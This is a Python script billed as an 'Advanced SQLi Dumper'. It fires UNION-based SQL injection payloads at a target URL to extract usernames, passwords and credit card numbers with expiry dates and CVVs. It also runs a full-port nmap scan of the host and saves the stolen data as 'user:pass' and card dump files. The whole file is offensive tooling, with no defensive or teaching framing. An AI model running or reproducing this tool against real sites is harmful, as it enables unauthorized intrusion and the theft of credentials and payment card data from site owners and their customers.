#!/usr/bin/env python3
"""
🐉 ADVANCED SQLi DUMPER
User/Pass Dump | CC Dump | Protocol Dump
"""

import os
import sys
import re
import time
import json
import requests
import subprocess
from datetime import datetime
from urllib.parse import urlparse

class AdvancedDumper:
    def __init__(self):
        self.results = {
            'users': [],
            'passwords': [],
            'ccs': [],
            'protocols': [],
            'news': []
        }
        self.stats = {
            'total': 0,
            'users_found': 0,
            'pass_found': 0,
            'cc_found': 0,
            'protocols_found': 0
        }
    
    def dump_user_pass(self, url):
        """Dump user/pass from SQLi vulnerable URL"""
        results = []
        payloads = [
            "1 UNION SELECT username,password FROM users",
            "1 UNION SELECT user,pass FROM admin",
            "1 UNION SELECT email,password FROM members",
            "1 UNION SELECT name,pass FROM admins",
            "1 AND 1=2 UNION SELECT username,password FROM accounts"
        ]
        
        for payload in payloads:
            try:
                test_url = f"{url}?id={payload.replace(' ', '%20')}"
                response = requests.get(test_url, timeout=30)
                
                if response.status_code == 200:
                    # Extract potential user/pass pairs
                    lines = response.text.split('\n')
                    for line in lines:
                        if ':' in line or '|' in line:
                            parts = re.split(r'[:|]', line)
                            if len(parts) >= 2:
                                results.append({
                                    'user': parts[0].strip(),
                                    'pass': parts[1].strip() if len(parts) > 1 else ''
                                })
            except:
                pass
        
        self.results['users'].extend(results)
        self.results['passwords'].extend([r['pass'] for r in results])
        self.stats['users_found'] = len(results)
        self.stats['pass_found'] = len([r['pass'] for r in results if r['pass']])
        
        return results
    
    def dump_ccs(self, url):
        """Dump credit cards from SQLi vulnerable URL"""
        results = []
        payloads = [
            "1 UNION SELECT card_number,expiry,cvv FROM cards",
            "1 UNION SELECT cc_number,cc_expiry,cc_cvv FROM credit_cards",
            "1 UNION SELECT card_num,exp_date,security_code FROM payment_info"
        ]
        
        for payload in payloads:
            try:
                test_url = f"{url}?id={payload.replace(' ', '%20')}"
                response = requests.get(test_url, timeout=30)
                
                if response.status_code == 200:
                    # Extract card patterns
                    cards = re.findall(r'(\d{12,16})\|(\d{1,2})\|(\d{2,4})\|(\d{3,4})', response.text)
                    for cc in cards:
                        results.append({
                            'card': f"{cc[0]}|{cc[1]}|{cc[2]}|{cc[3]}"
                        })
            except:
                pass
        
        self.results['ccs'] = results
        self.stats['cc_found'] = len(results)
        
        return results
    
    def dump_protocols(self, url):
        """Dump protocols and network info"""
        results = []
        try:
            parsed = urlparse(url)
            host = parsed.netloc
            
            # Get server info
            response = requests.get(url, timeout=30)
            headers = response.headers
            
            protocols = {
                'server': headers.get('Server', 'Unknown'),
                'powered_by': headers.get('X-Powered-By', 'Unknown'),
                'content_type': headers.get('Content-Type', 'Unknown'),
                'host': host,
                'protocol': parsed.scheme
            }
            
            results.append(protocols)
            
            # Try to get more info
            try:
                subprocess.run(['nmap', '-sV', '-p-', host], capture_output=True, timeout=60)
            except:
                pass
            
        except:
            pass
        
        self.results['protocols'] = results
        self.stats['protocols_found'] = len(results)
        
        return results
    
    def dump_news(self, url):
        """Dump news and data from site"""
        results = []
        try:
            response = requests.get(url, timeout=30)
            
            if response.status_code == 200:
                # Extract news-like content
                text = response.text
                
                # Find interesting content
                content_patterns = [
                    r'<article>(.*?)</article>',
                    r'<p>(.*?)</p>',
                    r'<h\d>(.*?)</h\d>'
                ]
                
                for pattern in content_patterns:
                    matches = re.findall(pattern, text, re.DOTALL)
                    for match in matches[:10]:
                        cleaned = re.sub(r'<[^>]+>', '', match)
                        if len(cleaned) > 50:
                            results.append(cleaned[:500])
            else:
                results.append(f"Site returned status: {response.status_code}")
                
        except Exception as e:
            results.append(f"Error: {str(e)[:100]}")
        
        self.results['news'] = results
        
        return results
    
    def dump_all(self, url):
        """Dump everything from URL"""
        print(f"\n🗄️ Dumping from: {url}")
        
        print("\n📊 User/Pass Dump...")
        users = self.dump_user_pass(url)
        print(f"   Found {len(users)} users")
        
        print("\n💳 CC Dump...")
        ccs = self.dump_ccs(url)
        print(f"   Found {len(ccs)} CCs")
        
        print("\n🔧 Protocol Dump...")
        protocols = self.dump_protocols(url)
        print(f"   Found {len(protocols)} protocols")
        
        print("\n📰 News Dump...")
        news = self.dump_news(url)
        print(f"   Found {len(news)} news items")
        
        return self.results
    
    def save_results(self, target_type, filename=None):
        if not filename:
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            filename = f"dump_{target_type}_{timestamp}.txt"
        
        with open(filename, 'w') as f:
            f.write("# " + "="*60 + "\n")
            f.write(f"# 🐉 SQLi DUMP - {target_type.upper()}\n")
            f.write(f"# Generated: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write("# " + "="*60 + "\n\n")
            
            if target_type == 'userpass':
                f.write("💎 USER/PASS DUMPS:\n")
                f.write("-"*40 + "\n")
                for item in self.results['users']:
                    f.write(f"{item['user']}:{item['pass']}\n")
            
            elif target_type == 'cc':
                f.write("💳 CC DUMPS:\n")
                f.write("-"*40 + "\n")
                for item in self.results['ccs']:
                    f.write(f"{item['card']}\n")
            
            elif target_type == 'protocol':
                f.write("🔧 PROTOCOL DUMPS:\n")
                f.write("-"*40 + "\n")
                for item in self.results['protocols']:
                    f.write(f"{json.dumps(item, indent=2)}\n")
            
            elif target_type == 'news':
                f.write("📰 NEWS DUMPS:\n")
                f.write("-"*40 + "\n")
                for item in self.results['news']:
                    f.write(f"{item}\n")
                    f.write("-"*40 + "\n")
        
        return filename